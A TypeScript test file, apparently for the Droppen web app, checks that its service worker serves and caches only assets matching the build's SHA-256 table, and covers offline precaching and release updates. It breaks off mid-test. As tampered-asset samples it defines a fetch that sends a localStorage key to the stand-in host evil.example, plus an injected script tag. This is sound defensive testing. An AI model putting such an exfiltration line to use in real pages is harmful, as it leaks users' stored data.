// The service worker (public/sw.js) run against fake worker globals: it serves
// and caches only the bytes its build lists (INTEGRITY, SHELL_SHA256), and a
// tapped notification leads only to a path of this origin. Also the build
// step that writes the table (build/service-worker.ts).

import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { CANONICAL_HUB as VERIFIER_CANONICAL_HUB } from "../../scripts/verify-web.mjs";
import { cloudConfig } from "../build/cloud-mode.js";
import { CANONICAL_HUB, fillServiceWorker, inlineScriptSources } from "../build/service-worker.js";
import { pickLanguage } from "../src/i18n/match.js";

const ORIGIN = "https://droppen.test";
const SOURCE = readFileSync(new URL("../public/sw.js", import.meta.url), "utf8");
/** The worker's cache (bumped by hand as the kill switch: docs/web-integrity.md). */
const CACHE = /^const CACHE = "([^"]+)";$/m.exec(SOURCE)![1]!;
/** Where a build's cache says its install finished: a cache without it is an unfinished one. */
const COMPLETE = /^const COMPLETE = "([^"]+)";$/m.exec(SOURCE)![1]!;
const sha = (bytes: string | Uint8Array) => createHash("sha256").update(bytes).digest("hex");

const APP = "console.log('the app')";
const VENDOR = "export const lib = 1;";
const EVIL = "fetch('https://evil.example/' + localStorage.key(0))";
const SHELL = `<!doctype html><html><head><title>Droppen</title></head><body><script type="module" src="/assets/app-1.js"></script></body></html>`;
/** A built shell with an inline boot script, as the real one has. */
const BOOT = "document.documentElement.dataset.boot = '1'";
const BUILT = SHELL.replace("<title>Droppen</title>", `<title>Droppen</title><script>${BOOT}</script>`);
const marked = (origin = "wss://droppen.test") => SHELL.replace("<head>", `<head><meta name="droppen-hub" content="${origin}" />`);
/** The marker as a host that has not been updated yet writes it: still read for one release. */
const legacyMarked = (origin = "wss://droppen.test") => SHELL.replace("<head>", `<head><meta name="rh-hub" content="${origin}" />`);
const JS = { "content-type": "text/javascript; charset=utf-8" };
const HTML = { "content-type": "text/html; charset=utf-8" };

/** One Cache: request URL → response, as the browser keeps them. */
class FakeCache {
  entries = new Map<string, Response>();
  /** Each entry's body size, for {@link Storage}'s quota. */
  sizes = new Map<string, number>();
  constructor(private readonly storage?: Storage) {}
  private key(req: Request | string) {
    return new URL(typeof req === "string" ? req : req.url, ORIGIN).href;
  }
  async match(req: Request | string) {
    return this.entries.get(this.key(req))?.clone();
  }
  async put(req: Request | string, res: Response) {
    const key = this.key(req);
    const size = (await res.clone().arrayBuffer()).byteLength;
    if (this.storage && this.storage.used() - (this.sizes.get(key) ?? 0) + size > this.storage.limit) {
      throw new DOMException("the origin's storage is full", "QuotaExceededError");
    }
    this.entries.set(key, res.clone());
    this.sizes.set(key, size);
  }
  async delete(req: Request | string) {
    this.sizes.delete(this.key(req));
    return this.entries.delete(this.key(req));
  }
  async keys() {
    return [...this.entries.keys()].map((url) => new Request(url));
  }
  async text(path: string) {
    return (await this.match(path))?.text();
  }
  /** Mark this as a cache whose install finished. */
  async finished() {
    await this.put(COMPLETE, new Response("{}", { headers: { "content-type": "application/json" } }));
    return this;
  }
  /** Its paths, sorted. */
  async paths() {
    return (await this.keys()).map((r) => new URL(r.url).pathname).sort();
  }
}

/** The browser's Cache Storage for one origin, with a quota every cache it opens shares (bytes of bodies). */
class Storage extends Map<string, FakeCache> {
  constructor(public limit = Number.POSITIVE_INFINITY) {
    super();
  }
  used() {
    let bytes = 0;
    for (const cache of this.values()) for (const size of cache.sizes.values()) bytes += size;
    return bytes;
  }
}

/** A network answer: its body and headers, and, for a response that is not a plain 200 from its own URL, what else it says. */
type Answer = [string, Record<string, string>] | [string, Record<string, string>, { status?: number; url?: string; redirected?: boolean }] | number;

type Listener = (event: any) => void;

/**
 * Load sw.js with the build's markers filled in (`table`, `shell`) into a fake
 * worker: its `caches`, a `fetch` answering from `network` (path → [body,
 * headers] or a status), `clients` that record what they were asked.
 */
function worker(
  opts: {
    network?: Record<string, Answer>;
    precache?: string[];
    precacheCloud?: string[];
    languages?: Record<string, { prefix: string; files: string[] }>;
    table?: Record<string, string>;
    shell?: string;
    scripts?: string[];
    httpCache?: Record<string, string>;
    hub?: string;
    /** The worker's `navigator`: its `languages` and `language`. */
    navigator?: { languages?: string[]; language?: string };
    /** The build's id, which names its own cache. */
    build?: string;
    /** The browser's Cache Storage, when another worker of this origin shares it. */
    stores?: Map<string, FakeCache>;
    /** The worker's source, when not public/sw.js as it is (the kill switch). */
    source?: string;
    /** Called with each path the worker fetches, before the network answers. */
    onFetch?: (path: string) => void;
  } = {},
) {
  const source = opts.source ?? SOURCE;
  const table = opts.table ?? { "/assets/app-1.js": sha(APP), "/assets/vendor-1.js": sha(VENDOR) };
  const build = opts.build ?? "test";
  const text = source.replace("const PRECACHE = [];", `const PRECACHE = ${JSON.stringify(opts.precache ?? [])};`)
    .replace("const PRECACHE_CLOUD = [];", `const PRECACHE_CLOUD = ${JSON.stringify(opts.precacheCloud ?? [])};`)
    .replace("const INTEGRITY = {};", `const INTEGRITY = ${JSON.stringify(table)};`)
    .replace('const SHELL_SHA256 = "";', `const SHELL_SHA256 = ${JSON.stringify(opts.shell ?? sha(SHELL))};`)
    .replace("const SHELL_SCRIPTS = [];", `const SHELL_SCRIPTS = ${JSON.stringify(opts.scripts ?? [])};`)
    .replace('const HUB_ORIGIN = "";', `const HUB_ORIGIN = ${JSON.stringify(opts.hub ?? "")};`)
    .replace("const LANGUAGES = {};", `const LANGUAGES = ${JSON.stringify(opts.languages ?? {})};`)
    .replace('const BUILD = "";', `const BUILD = ${JSON.stringify(build)};`);
  assert.notEqual(text, source, "the markers are there to fill in");
  /** This build's own cache, as the worker names it. */
  const generation = /^const CACHE = "([^"]+)";$/m.exec(source)![1]!;
  const own = source.includes('const BUILD = "";') ? `${generation}-${build}` : generation;
  const stores = opts.stores ?? new Storage();
  const caches = {
    async open(name: string) {
      if (!stores.has(name)) stores.set(name, new FakeCache(stores instanceof Storage ? stores : undefined));
      return stores.get(name)!;
    },
    async keys() {
      return [...stores.keys()];
    },
    async delete(name: string) {
      return stores.delete(name);
    },
  };
  const network = { ...(opts.network ?? {}) };
  // The browser's HTTP cache: what a plain fetch gets first; `cache: "reload"`
  // passes it by, `only-if-cached` gets nothing else (a network error without it).
  const httpCache = { ...(opts.httpCache ?? {}) };
  const fetched: string[] = [];
  const fetch = async (input: Request | string, init?: { cache?: string }) => {
    const url = new URL(typeof input === "string" ? input : input.url, ORIGIN);
    const reload = init?.cache === "reload";
    const cachedOnly = init?.cache === "only-if-cached";
    fetched.push(`${url.pathname}${reload ? " (reload)" : cachedOnly ? " (only-if-cached)" : ""}`);
    opts.onFetch?.(url.pathname);
    if (!reload && httpCache[url.pathname] !== undefined) return new Response(httpCache[url.pathname], { headers: JS });
    if (cachedOnly) throw new TypeError("Failed to fetch");
    const answer = network[url.pathname];
    if (answer === undefined) throw new TypeError("Failed to fetch");
    if (typeof answer === "number") return new Response("not found", { status: answer });
    const [body, headers, as] = answer;
    const res = new Response(body, { status: as?.status ?? 200, headers });
    if (as?.url !== undefined) Object.defineProperty(res, "url", { value: as.url });
    if (as?.redirected) Object.defineProperty(res, "redirected", { value: true });
    return res;
  };
  const listeners = new Map<string, Listener[]>();
  const opened: string[] = [];
  const posted: unknown[] = [];
  const windows: { focus(): Promise<void>; postMessage(m: unknown): void }[] = [];
  let skipped = false;
  const self = {
    location: new URL(`${ORIGIN}/sw.js`),
    addEventListener(type: string, fn: Listener) {
      listeners.set(type, [...(listeners.get(type) ?? []), fn]);
    },
    skipWaiting: async () => void (skipped = true),
    registration: { showNotification: async () => undefined },
    clients: {
      claim: async () => undefined,
      matchAll: async () => windows,
      openWindow: async (url: string) => void opened.push(url),
    },
  };
  new Function("self", "caches", "fetch", "crypto", "navigator", text)(self, caches, fetch, globalThis.crypto, opts.navigator ?? {});

  /** Dispatch `type` and wait for everything it waits on; the response, for a fetch. */
  async function dispatch(type: string, extra: Record<string, unknown> = {}): Promise<Response | undefined> {
    const waits: Promise<unknown>[] = [];
    let responded: Promise<Response> | undefined;
    const event = { ...extra, waitUntil: (p: Promise<unknown>) => void waits.push(p), respondWith: (p: Promise<Response>) => void (responded = p) };
    for (const fn of listeners.get(type) ?? []) fn(event);
    const res = responded ? await responded : undefined;
    // A promise waited on may add another (a fetch puts its copy once it has the response).
    for (let i = 0; i < waits.length; i++) await waits[i];
    return res;
  }
  return {
    stores,
    network,
    httpCache,
    fetched,
    opened,
    posted,
    windows,
    /** Whether it asked to take over at once (`skipWaiting`). */
    get skipped() {
      return skipped;
    },
    cacheName: own,
    cache: () => caches.open(own),
    install: () => dispatch("install"),
    activate: () => dispatch("activate"),
    get: (path: string) => dispatch("fetch", { request: new Request(`${ORIGIN}${path}`) }),
    navigate: (path: string) => dispatch("fetch", { request: { url: `${ORIGIN}${path}`, method: "GET", mode: "navigate" } }),
    tap: (url: unknown) => dispatch("notificationclick", { notification: { close() {}, data: { url } } }),
  };
}

test("an asset whose bytes are its build's is fetched, cached and served from the cache", async () => {
  const sw = worker({ network: { "/assets/app-1.js": [APP, JS] } });
  const first = await sw.get("/assets/app-1.js");
  assert.equal(await first!.text(), APP);
  assert.equal(await (await sw.cache()).text("/assets/app-1.js"), APP);
  delete sw.network["/assets/app-1.js"];
  const again = await sw.get("/assets/app-1.js");
  assert.equal(await again!.text(), APP, "from the cache, the network gone");
});

test("a tampered copy in the cache is never served: it is deleted and the asset fetched again", async () => {
  const sw = worker({ network: { "/assets/vendor-1.js": [VENDOR, JS] } });
  // What a page's script (or an earlier delivery) put there, under the stable vendor name.
  await (await sw.cache()).put("/assets/vendor-1.js", new Response(EVIL, { headers: JS }));
  const res = await sw.get("/assets/vendor-1.js");
  assert.equal(await res!.text(), VENDOR);
  assert.equal(await (await sw.cache()).text("/assets/vendor-1.js"), VENDOR, "the good copy replaced it");
});

test("a tampered asset from the network is refused and never cached", async () => {
  const sw = worker({ network: { "/assets/app-1.js": [EVIL, JS] } });
  const res = await sw.get("/assets/app-1.js");
  assert.equal(res!.status, 502);
  assert.doesNotMatch(await res!.text(), /evil/);
  assert.equal(await (await sw.cache()).match("/assets/app-1.js"), undefined);
  assert.deepEqual(sw.fetched, ["/assets/app-1.js", "/assets/app-1.js (reload)"], "asked the network itself once more");
});

test("a bad copy in the browser's HTTP cache is passed by for the network's", async () => {
  const sw = worker({ network: { "/assets/app-1.js": [APP, JS] }, httpCache: { "/assets/app-1.js": EVIL } });
  const res = await sw.get("/assets/app-1.js");
  assert.equal(await res!.text(), APP);
  assert.equal(await (await sw.cache()).text("/assets/app-1.js"), APP);
});

test("HTML answered for an asset is neither served as it nor cached; a 404 passes through", async () => {
  const sw = worker({ network: { "/assets/app-1.js": [SHELL, HTML], "/assets/vendor-1.js": 404 } });
  assert.equal((await sw.get("/assets/app-1.js"))!.status, 502);
  assert.equal((await sw.get("/assets/vendor-1.js"))!.status, 404);
  assert.equal((await (await sw.cache()).keys()).length, 0);
});

test("an asset the build does not list comes from the network and is never kept; a cached copy of it is dropped", async () => {
  const sw = worker({ network: { "/assets/newer-2.js": ["newer", JS] } });
  await (await sw.cache()).put("/assets/newer-2.js", new Response(EVIL, { headers: JS }));
  const res = await sw.get("/assets/newer-2.js");
  assert.equal(await res!.text(), "newer");
  assert.equal(await (await sw.cache()).match("/assets/newer-2.js"), undefined);
});

test("an unlisted /assets/* path answered with 200 text/html is normalized to 404 no-store", async () => {
  const sw = worker({ network: { "/assets/stale-0.js": [SHELL, HTML] } });
  const res = await sw.get("/assets/stale-0.js");
  assert.equal(res!.status, 404);
  assert.equal(res!.headers.get("cache-control"), "no-store");
  assert.equal(await (await sw.cache()).match("/assets/stale-0.js"), undefined);
});

test("install precaches the shell and the boot set only with the listed bytes, replacing a tampered copy, and fails without them", async () => {
  const sw = worker({ precache: ["/assets/app-1.js", "/assets/vendor-1.js"], network: { "/sessions": [SHELL, HTML], "/assets/app-1.js": [APP, JS], "/assets/vendor-1.js": [VENDOR, JS] } });
  await (await sw.cache()).put("/assets/app-1.js", new Response(EVIL, { headers: JS }));
  await sw.install();
  assert.equal(sw.skipped, true);
  assert.equal(await (await sw.cache()).text("/"), SHELL);
  assert.equal(await (await sw.cache()).text("/assets/app-1.js"), APP);
  assert.equal(await (await sw.cache()).text("/assets/vendor-1.js"), VENDOR);

  // Bytes that are not the listed ones, from the network as from the HTTP cache: never kept, and the install fails.
  const tampered = worker({ precache: ["/assets/app-1.js", "/assets/vendor-1.js"], network: { "/sessions": [SHELL, HTML], "/assets/app-1.js": [APP, JS], "/assets/vendor-1.js": [EVIL, JS] } });
  await assert.rejects(tampered.install(), /vendor-1\.js/);
  assert.equal(tampered.skipped, false);
  assert.equal(await (await tampered.cache()).match("/assets/vendor-1.js"), undefined);
});

test("install precaches the translations of the languages this browser shows, with the listed bytes, and no other's", async () => {
  const ZH = "export default { settings: '设置' }";
  const JA = "export default { settings: '設定' }";
  const languages = {
    "zh-CN": { prefix: "/assets/lang-zh-CN-", files: ["/assets/lang-zh-CN-2.js"] },
    ja: { prefix: "/assets/lang-ja-", files: ["/assets/lang-ja-2.js"] },
  };
  const table = { "/assets/app-1.js": sha(APP), "/assets/lang-zh-CN-2.js": sha(ZH), "/assets/lang-ja-2.js": sha(JA) };
  const languageFetches = (sw: { fetched: string[] }) => sw.fetched.filter((f) => f.includes("/lang-") && !f.endsWith("(only-if-cached)"));

  // The first install: the page fetched its zh-CN translations before any worker saw its requests.
  const first = worker({ precache: ["/assets/app-1.js"], languages, table, httpCache: { "/assets/app-1.js": APP, "/assets/lang-zh-CN-2.js": ZH }, network: { "/sessions": [SHELL, HTML], "/assets/lang-ja-2.js": [JA, JS] } });
  await first.install();
  assert.equal(await (await first.cache()).text("/assets/lang-zh-CN-2.js"), ZH, "from the HTTP cache");
  assert.equal(await (await first.cache()).match("/assets/lang-ja-2.js"), undefined);
  assert.deepEqual(languageFetches(first), ["/assets/lang-zh-CN-2.js"], "ja not fetched at all");

  // A release: the older build's ja chunk in its cache says this browser shows ja; the new one comes before the reload.
  const update = worker({ precache: ["/assets/app-1.js"], languages, table, network: { "/sessions": [SHELL, HTML], "/assets/app-1.js": [APP, JS], "/assets/lang-ja-2.js": [JA, JS], "/assets/lang-zh-CN-2.js": [ZH, JS] } });
  const older = await new FakeCache().finished();
  await older.put("/assets/lang-ja-1.js", new Response("export default {}", { headers: JS }));
  update.stores.set(`${CACHE}-older`, older);
  await update.install();
  assert.equal(await (await update.cache()).text("/assets/lang-ja-2.js"), JA);
  assert.deepEqual(languageFetches(update), ["/assets/lang-ja-2.js"], "zh-CN not fetched at all");
  await update.activate();
  assert.deepEqual([...update.stores.keys()], [update.cacheName], "the older build's cache goes on activate");
  assert.equal(await (await update.cache()).match("/assets/lang-ja-1.js"), undefined, "and its chunk with it");

  // An English reader's browser: none.
  const english = worker({ precache: ["/assets/app-1.js"], languages, table, network: { "/sessions": [SHELL, HTML], "/assets/app-1.js": [APP, JS], "/assets/lang-ja-2.js": [JA, JS], "/assets/lang-zh-CN-2.js": [ZH, JS] } });
  await english.install();
  assert.deepEqual(languageFetches(english), []);
  assert.deepEqual(await (await english.cache()).paths(), ["/", COMPLETE, "/assets/app-1.js"].sort());

  // Bytes that are not the listed ones are not kept, from either cache or the network, and the install fails.
  const tampered = worker({ precache: [], languages, table, httpCache: { "/assets/lang-zh-CN-2.js": EVIL }, network: { "/sessions": [SHELL, HTML], "/assets/lang-zh-CN-2.js": [EVIL, JS] } });
  await assert.rejects(tampered.install(), /lang-zh-CN-2\.js/);
  assert.equal(await (await tampered.cache()).match("/assets/lang-zh-CN-2.js"), undefined);
});

test("install precaches cloud translation chunks on hub-served pages only so offline cloud opens stay translated", async () => {
  const ZH_BOOT = "export default { settings: '设置' }";
  const ZH_CLOUD = "export default { 'my devices': '我的设备' }";
  const JA_BOOT = "export default { settings: '設定' }";
  const JA_CLOUD = "export default { 'my devices': 'マイデバイス' }";
  const languages = {
    "zh-CN": {
      prefix: "/assets/lang-zh-CN-",
      files: ["/assets/lang-zh-CN-2.js"],
      cloud: { prefix: "/assets/lang-cloud-zh-CN-", files: ["/assets/lang-cloud-zh-CN-2.js"] },
    },
    ja: {
      prefix: "/assets/lang-ja-",
      files: ["/assets/lang-ja-2.js"],
      cloud: { prefix: "/assets/lang-cloud-ja-", files: ["/assets/lang-cloud-ja-2.js"] },
    },
  };
  const table = {
    "/assets/app-1.js": sha(APP),
    "/assets/cloud-1.js": sha(VENDOR),
    "/assets/lang-zh-CN-2.js": sha(ZH_BOOT),
    "/assets/lang-cloud-zh-CN-2.js": sha(ZH_CLOUD),
    "/assets/lang-ja-2.js": sha(JA_BOOT),
    "/assets/lang-cloud-ja-2.js": sha(JA_CLOUD),
  };
  const network: Record<string, [string, Record<string, string>]> = {
    "/assets/app-1.js": [APP, JS],
    "/assets/cloud-1.js": [VENDOR, JS],
    "/assets/lang-zh-CN-2.js": [ZH_BOOT, JS],
    "/assets/lang-cloud-zh-CN-2.js": [ZH_CLOUD, JS],
    "/assets/lang-ja-2.js": [JA_BOOT, JS],
    "/assets/lang-cloud-ja-2.js": [JA_CLOUD, JS],
  };

  // Hub-served page after an upgrade (its shell carries the hub's marker): install precaches BOTH boot and cloud chunks for zh-CN, not ja.
  const hubSw = worker({
    precache: ["/assets/app-1.js"],
    precacheCloud: ["/assets/cloud-1.js"],
    languages,
    table,
    navigator: { languages: ["zh-CN"], language: "zh-CN" },
    network: { ...network, "/sessions": [marked(CANONICAL_HUB), HTML] },
  });
  await hubSw.install();
  await hubSw.activate();
  assert.equal(await (await hubSw.cache()).text("/assets/lang-zh-CN-2.js"), ZH_BOOT);
  assert.equal(await (await hubSw.cache()).text("/assets/lang-cloud-zh-CN-2.js"), ZH_CLOUD, "cloud chunk precached on hub");
  assert.equal(await (await hubSw.cache()).match("/assets/lang-cloud-ja-2.js"), undefined, "unshown language cloud chunk skipped");
  // Going offline afterwards still serves the cloud translation chunk cleanly.
  for (const p of Object.keys(hubSw.network)) delete hubSw.network[p];
  assert.equal(await (await hubSw.get("/assets/lang-cloud-zh-CN-2.js"))!.text(), ZH_CLOUD);

  // Local page (not served by hub): only boot lang-zh-CN is precached, never lang-cloud-zh-CN.
  const localSw = worker({
    precache: ["/assets/app-1.js"],
    precacheCloud: ["/assets/cloud-1.js"],
    languages,
    table,
    navigator: { languages: ["zh-CN"], language: "zh-CN" },
    network: { ...network, "/sessions": [SHELL, HTML] },
  });
  await localSw.install();
  assert.equal(await (await localSw.cache()).text("/assets/lang-zh-CN-2.js"), ZH_BOOT);
  assert.equal(await (await localSw.cache()).match("/assets/lang-cloud-zh-CN-2.js"), undefined, "local page skips cloud chunk");
});

test("the first release with per-language chunks, or after the kill switch: the language the browser's own languages pick is precached", async () => {
  const ZH = "export default { settings: '設定' }";
  const languages = {
    "zh-CN": { prefix: "/assets/lang-zh-CN-", files: ["/assets/lang-zh-CN-2.js"] },
    "zh-TW": { prefix: "/assets/lang-zh-TW-", files: ["/assets/lang-zh-TW-2.js"] },
  };
  const table = { "/assets/app-2.js": sha(APP), "/assets/lang-zh-CN-2.js": sha("zh-CN"), "/assets/lang-zh-TW-2.js": sha(ZH) };
  // The older build's worker kept its boot set, no language chunk among it; the page never fetched this build's.
  const sw = worker({ precache: ["/assets/app-2.js"], languages, table, navigator: { languages: ["fr-FR", "zh-HK", "en"], language: "fr-FR" }, network: { "/sessions": [SHELL, HTML], "/assets/app-2.js": [APP, JS], "/assets/lang-zh-TW-2.js": [ZH, JS], "/assets/lang-zh-CN-2.js": ["zh-CN", JS] } });
  await (await sw.cache()).put("/assets/app-1.js", new Response(APP, { headers: JS }));
  await sw.install();
  await sw.activate();
  assert.equal(await (await sw.cache()).text("/assets/lang-zh-TW-2.js"), ZH);
  assert.equal(await (await sw.cache()).match("/assets/lang-zh-CN-2.js"), undefined);
  // Offline, the reload after it finds its words.
  for (const path of Object.keys(sw.network)) delete sw.network[path];
  assert.equal(await (await sw.get("/assets/lang-zh-TW-2.js"))!.text(), ZH);
});

test("the worker picks the browser's language by the page's own rule (match.ts)", async () => {
  const languages = {
    "zh-CN": { prefix: "/assets/lang-zh-CN-", files: ["/assets/lang-zh-CN-2.js"] },
    "zh-TW": { prefix: "/assets/lang-zh-TW-", files: ["/assets/lang-zh-TW-2.js"] },
    ja: { prefix: "/assets/lang-ja-", files: ["/assets/lang-ja-2.js"] },
  };
  const table = Object.fromEntries(Object.keys(languages).map((lang) => [`/assets/lang-${lang}-2.js`, sha(lang)]));
  const network = Object.fromEntries(Object.keys(languages).map((lang): [string, [string, Record<string, string>]] => [`/assets/lang-${lang}-2.js`, [lang, JS]]));
  const cases: [string[] | undefined, string][] = [
    [["zh-CN"], "zh-CN"],
    [["zh-Hant-TW"], "zh-CN"],
    [["zh-Hans-HK", "ja"], "zh-CN"],
    [["zh_TW"], "zh-CN"],
    [["ZH-hk"], "zh-CN"],
    [["zh-MO", "en"], "zh-CN"],
    [["fr-FR", "ja-JP", "zh-CN"], "zh-CN"],
    [["de-DE", "zh-Hant", "ja"], "zh-CN"],
    [["en-US", "zh-CN"], "zh-CN"],
    [["ko-KR", "es"], "zh-CN"],
    [[], "zh-CN"],
    [undefined, "ja"],
    [["", "yue-Hant-HK", "jav"], "zh-CN"],
    [["ko-KR"], "fr"],
  ];
  for (const [languagesOfBrowser, language] of cases) {
    const sw = worker({ precache: [], languages, table, network: { ...network, "/sessions": [SHELL, HTML] }, navigator: { languages: languagesOfBrowser, language } });
    await sw.install();
    const kept = (await (await sw.cache()).keys()).flatMap((r) => /lang-([\w-]+)-2\.js$/.exec(new URL(r.url).pathname)?.[1] ?? []);
    const want = pickLanguage([...(languagesOfBrowser ?? []), language]);
    assert.deepEqual(kept, want === "en" ? [] : [want], `${JSON.stringify(languagesOfBrowser)} / ${language}: the page shows ${want}`);
  }
});

test("install precaches the cloud app's chunks too, only on a page a hub serves: the shell it fetches says", async () => {
  const CLOUD = "export const cloud = 1;";
  const table = { "/assets/app-1.js": sha(APP), "/assets/cloud-app-1.js": sha(CLOUD) };
  const network = { "/assets/app-1.js": [APP, JS], "/assets/cloud-app-1.js": [CLOUD, JS] } as Record<string, [string, Record<string, string>]>;
  const opts = { table, precache: ["/assets/app-1.js"], precacheCloud: ["/assets/cloud-app-1.js"] };
  // A shell with a hub's marker: its page boots from the cloud chunks too.
  const hub = worker({ ...opts, network: { ...network, "/sessions": [marked(), HTML] } });
  await hub.install();
  assert.equal(await (await hub.cache()).text("/assets/cloud-app-1.js"), CLOUD);
  assert.equal(await (await hub.cache()).text("/assets/app-1.js"), APP);
  assert.deepEqual(hub.fetched, ["/sessions", "/assets/app-1.js", "/assets/cloud-app-1.js"]);
  // A local server's shell (no marker): only the local app's boot, whatever an earlier shell said.
  const local = worker({ ...opts, network: { ...network, "/sessions": [SHELL, HTML] } });
  await (await local.cache()).put("/", new Response(marked(), { headers: HTML }));
  await local.install();
  assert.equal(await (await local.cache()).text("/assets/app-1.js"), APP);
  assert.equal(await (await local.cache()).match("/assets/cloud-app-1.js"), undefined);
  assert.deepEqual(local.fetched, ["/sessions", "/assets/app-1.js"]);
  // A hub's page that loaded the cloud chunk before any worker saw its requests: from the HTTP cache.
  const firstHub = worker({ ...opts, network: { "/sessions": [marked(), HTML], "/assets/app-1.js": [APP, JS] }, httpCache: { "/assets/cloud-app-1.js": CLOUD } });
  await firstHub.install();
  assert.equal(await (await firstHub.cache()).text("/assets/cloud-app-1.js"), CLOUD, "from the HTTP cache");
  assert.equal(await (await firstHub.cache()).text("/assets/app-1.js"), APP);
});

test("activate drops other caches, unlisted and tampered assets, a foreign shell and anything else", async () => {
  const sw = worker({ network: { "/sessions": [marked(), HTML] } });
  const cache = await sw.cache();
  await cache.put("/assets/app-1.js", new Response(APP, { headers: JS }));
  await cache.put("/assets/vendor-1.js", new Response(EVIL, { headers: JS }));
  await cache.put("/assets/old-0.js", new Response("old", { headers: JS }));
  await cache.put("/__rh-sw/listed", new Response("{}", { headers: { "content-type": "application/json" } }));
  await cache.put("/", new Response(marked().replace("<title>Droppen</title>", "<title>Droppen</title><script>evil()</script>"), { headers: HTML }));
  sw.stores.set("rh-sw-v0-older", new FakeCache());
  await sw.activate();
  assert.deepEqual([...sw.stores.keys()], [sw.cacheName]);
  assert.deepEqual(await cache.paths(), ["/", COMPLETE, "/assets/app-1.js"].sort());
  assert.equal(await cache.text("/"), marked(), "the shell seeded from the network, this build's");
});

test("activate carries this build's assets from the old cache before dropping it", async () => {
  const LANG = "console.log('ja')";
  const sw = worker({ table: { "/assets/app-1.js": sha(APP), "/assets/lang-ja-1.js": sha(LANG) }, network: { "/sessions": [SHELL, HTML] } });
  const old = new FakeCache();
  await old.put("/assets/app-1.js", new Response(APP, { headers: JS }));
  await old.put("/assets/lang-ja-1.js", new Response(LANG, { headers: JS }));
  await old.put("/assets/gone-1.js", new Response("an older build's", { headers: JS }));
  await old.put("/", new Response(legacyMarked(), { headers: HTML }));
  sw.stores.set("rh-sw-v1", old);

  await sw.install();
  await sw.activate();
  const cache = await sw.cache();
  assert.equal(await cache.text("/assets/app-1.js"), APP, "a boot asset is carried over");
  assert.equal(await cache.text("/assets/lang-ja-1.js"), LANG, "and a language chunk the page had");
  assert.equal(await cache.match("/assets/gone-1.js"), undefined, "not a path this build lists");
  assert.equal(await cache.text("/"), SHELL, "the old shell is not this build's: its own is");
  assert.equal(sw.stores.has("rh-sw-v1"), false, "the old cache is gone");
});

/** Two releases: A, installed here and opening offline, and B, the one after it, which keeps the vendor chunk as it was. */
const SHELL_B = SHELL.replace("app-1", "app-2");
const APP_B = "console.log('the app, release B')";
const RELEASE_A = { build: "a", shell: sha(SHELL), precache: ["/assets/app-1.js", "/assets/vendor-1.js"], table: { "/assets/app-1.js": sha(APP), "/assets/vendor-1.js": sha(VENDOR) } };
const RELEASE_B = { build: "b", shell: sha(SHELL_B), precache: ["/assets/app-2.js", "/assets/vendor-1.js"], table: { "/assets/app-2.js": sha(APP_B), "/assets/vendor-1.js": sha(VENDOR) } };

/** Release A's worker, installed, in charge and offline: it opens the app from its cache. */
async function releaseA(stores: Map<string, FakeCache>) {
  const a = worker({ ...RELEASE_A, stores, network: { "/sessions": [SHELL, HTML], "/assets/app-1.js": [APP, JS], "/assets/vendor-1.js": [VENDOR, JS] } });
  await a.install();
  await a.activate();
  for (const path of Object.keys(a.network)) delete a.network[path];
  assert.equal(await (await a.navigate("/sessions"))!.text(), SHELL, "A opens offline");
  return a;
}

/** What the browser does with an update: install it, and let it take over only when that worked. The worker in charge after. */
async function update<W extends { install(): Promise<unknown>; activate(): Promise<unknown> }>(current: W, next: W): Promise<W> {
  if (!(await next.install().then(() => true, () => false))) return current;
  await next.activate();
  return next;
}

test("an update cut off before it has what it boots from never takes over, and the release before still opens offline", async () => {
  const cutOff: [string, Record<string, [string, Record<string, string>]>][] = [
    ["right after its sw.js", {}],
    ["after the new app chunk, before the shell", { "/assets/app-2.js": [APP_B, JS] }],
    ["after the shell, before the new app chunk", { "/sessions": [SHELL_B, HTML] }],
  ];
  for (const [when, network] of cutOff) {
    const stores = new Map<string, FakeCache>();
    const a = await releaseA(stores);
    const b = worker({ ...RELEASE_B, stores, network });
    const now = await update(a, b);
    // Reopened offline: whichever worker is in charge answers.
    assert.equal(await (await now.navigate("/sessions"))!.text(), SHELL, `${when}: A's shell still opens offline`);
    assert.equal(await (await now.get("/assets/app-1.js"))!.text(), APP, `${when}: and what it boots from`);
    assert.equal(await (await now.get("/assets/vendor-1.js"))!.text(), VENDOR, when);
    assert.equal(now, a, `${when}: B's install failed`);
    assert.equal(b.skipped, false, `${when}: and B never asked to take over`);
  }
});

test("an install answered with a shell that is not its build's fails: the release before stays in charge", async () => {
  const stores = new Map<string, FakeCache>();
  const a = await releaseA(stores);
  // The server already on a release after B, or something between rewriting the page.
  for (const shell of [SHELL.replace("app-1", "app-3"), SHELL_B.replace("</body>", "<script>evil()</script></body>")]) {
    const b = worker({ ...RELEASE_B, stores, network: { "/sessions": [shell, HTML], "/assets/app-2.js": [APP_B, JS], "/assets/vendor-1.js": [VENDOR, JS] } });
    assert.equal(await update(a, b), a);
    assert.equal(await (await a.navigate("/sessions"))!.text(), SHELL);
  }
});

test("an update with everything it boots from takes over, and only then drops the release before's cache", async () => {
  const stores = new Map<string, FakeCache>();
  const a = await releaseA(stores);
  // The unchanged vendor chunk is not on the network: it comes from A's cache.
  const b = worker({ ...RELEASE_B, stores, network: { "/sessions": [SHELL_B, HTML], "/assets/app-2.js": [APP_B, JS] } });
  await b.install();
  assert.equal(b.skipped, true, "a complete install asks to take over");
  assert.equal(await (await b.cache()).text("/"), SHELL_B, "the install keeps B's shell");
  assert.equal(await (await b.cache()).text("/assets/app-2.js"), APP_B);
  assert.equal(await (await b.cache()).text("/assets/vendor-1.js"), VENDOR, "an unchanged asset is carried from A's cache");
  assert.deepEqual(
    b.fetched.filter((f) => f.startsWith("/assets/")),
    ["/assets/app-2.js"],
    "and not fetched again",
  );
  assert.equal(await (await a.cache()).text("/"), SHELL, "A's cache is untouched until B takes over");

  await b.activate();
  assert.deepEqual([...stores.keys()], [b.cacheName], "then the release before's cache goes");
  for (const path of Object.keys(b.network)) delete b.network[path];
  assert.equal(await (await b.navigate("/sessions"))!.text(), SHELL_B, "B opens offline");
  assert.equal(await (await b.get("/assets/app-2.js"))!.text(), APP_B);
  assert.equal(await (await b.get("/assets/vendor-1.js"))!.text(), VENDOR);
});

test("the cache every build shared before is left alone by an update that fails, and carried by one that takes over", async () => {
  const stores = new Map<string, FakeCache>();
  // What a worker from before builds had their own caches kept, in the one cache they all shared.
  const shared = new FakeCache();
  await shared.put("/", new Response(SHELL, { headers: HTML }));
